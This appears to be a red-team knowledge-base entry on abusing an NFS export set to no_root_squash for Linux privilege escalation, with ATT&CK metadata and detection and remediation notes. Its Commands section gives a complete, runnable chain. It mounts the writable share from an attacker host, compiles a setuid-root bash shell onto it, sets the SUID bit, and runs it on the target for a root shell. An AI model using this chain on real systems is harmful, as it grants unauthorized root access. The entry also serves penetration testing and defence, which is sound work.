---
id: PE-NFS-NO-ROOT-SQUASH
title: "NFS no_root_squash Setuid Binary Abuse"
category: privilege-escalation
attack: ["T1548.001"]
platforms: ["linux", "network"]
tags: ["nfs", "no_root_squash", "suid", "exports", "misconfiguration"]
tools: ["showmount", "mount", "gcc", "nfs-common"]
risk: medium
---
# NFS no_root_squash Setuid Binary Abuse

> **ATT&CK:** T1548.001 · **Category:** Privilege Escalation · **Platforms:** linux, network · **OPSEC risk:** medium

## Overview

An NFS export configured with no_root_squash does not map a remote client's root (UID 0) down to the anonymous user, so a user who is root on any client machine can create files on the share owned by root - including setuid-root binaries. The attacker mounts the writable export from a box they control, drops a setuid-root shell, and then executes that binary on the target as a low-privileged user to gain root. It is a classic network-misconfiguration privesc frequently found on internal engagements and CTFs.

## Commands

```bash
# Enumerate NFS exports and their allowed clients on the target.
showmount -e <TARGET>
# If readable on the target, confirm the no_root_squash flag on the writable export.
cat /etc/exports 2>/dev/null
# On an attacker-controlled host (where you are root), mount the exported share read-write.
mkdir -p /mnt/nfs && mount -t nfs -o rw,vers=3 <TARGET>:/<EXPORT> /mnt/nfs
# Compile a tiny setuid-root shell directly onto the share; the #include keeps it compiling cleanly on modern gcc (which treats implicit declarations as errors).
printf '#include <unistd.h>\nint main(){setuid(0);setgid(0);execl("/bin/bash","bash","-p",(char*)0);return 0;}' > /mnt/nfs/x.c && gcc /mnt/nfs/x.c -o /mnt/nfs/rootsh
# Set it SUID root - permitted because the attacker is root on the NFS client and root is not squashed.
chown root:root /mnt/nfs/rootsh && chmod 4755 /mnt/nfs/rootsh
# On the TARGET as the low-privileged user, run the planted binary; setuid(0) + bash -p yields a root shell.
/<EXPORT_LOCAL_PATH>/rootsh
```

## Detection & OPSEC

NFS mount and access activity is visible server-side - rpc.mountd logs mount requests to syslog, and an auditd watch on the exported directory records file creation. The planted setuid binary is a durable on-disk artifact: file-integrity monitoring and a periodic 'find / -perm -4000 -type f' scan both surface it, and an unexpected root-owned SUID file in a shared/exported path is a clear IOC. Execution of the new binary followed by a root shell with odd parentage is caught by auditd execve logging and EDR. Medium noise, dominated by the persistent SUID artifact.

## Remediation

Keep root_squash (the default) on every export and add all_squash where clients should not create privileged files; mount/export with nosuid (and noexec where practical) so setuid bits on the share are ignored. Restrict exports to specific, trusted hosts rather than wildcards, and prefer NFSv4 with Kerberos (sec=krb5p) for authenticated, encrypted access. Audit /etc/exports regularly, run SUID sweeps on exported paths, and alert on new root-owned setuid files via FIM.

## References

- https://book.hacktricks.wiki/en/network-services-pentesting/nfs-service-pentesting.html
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md
- https://attack.mitre.org/techniques/T1548/001/

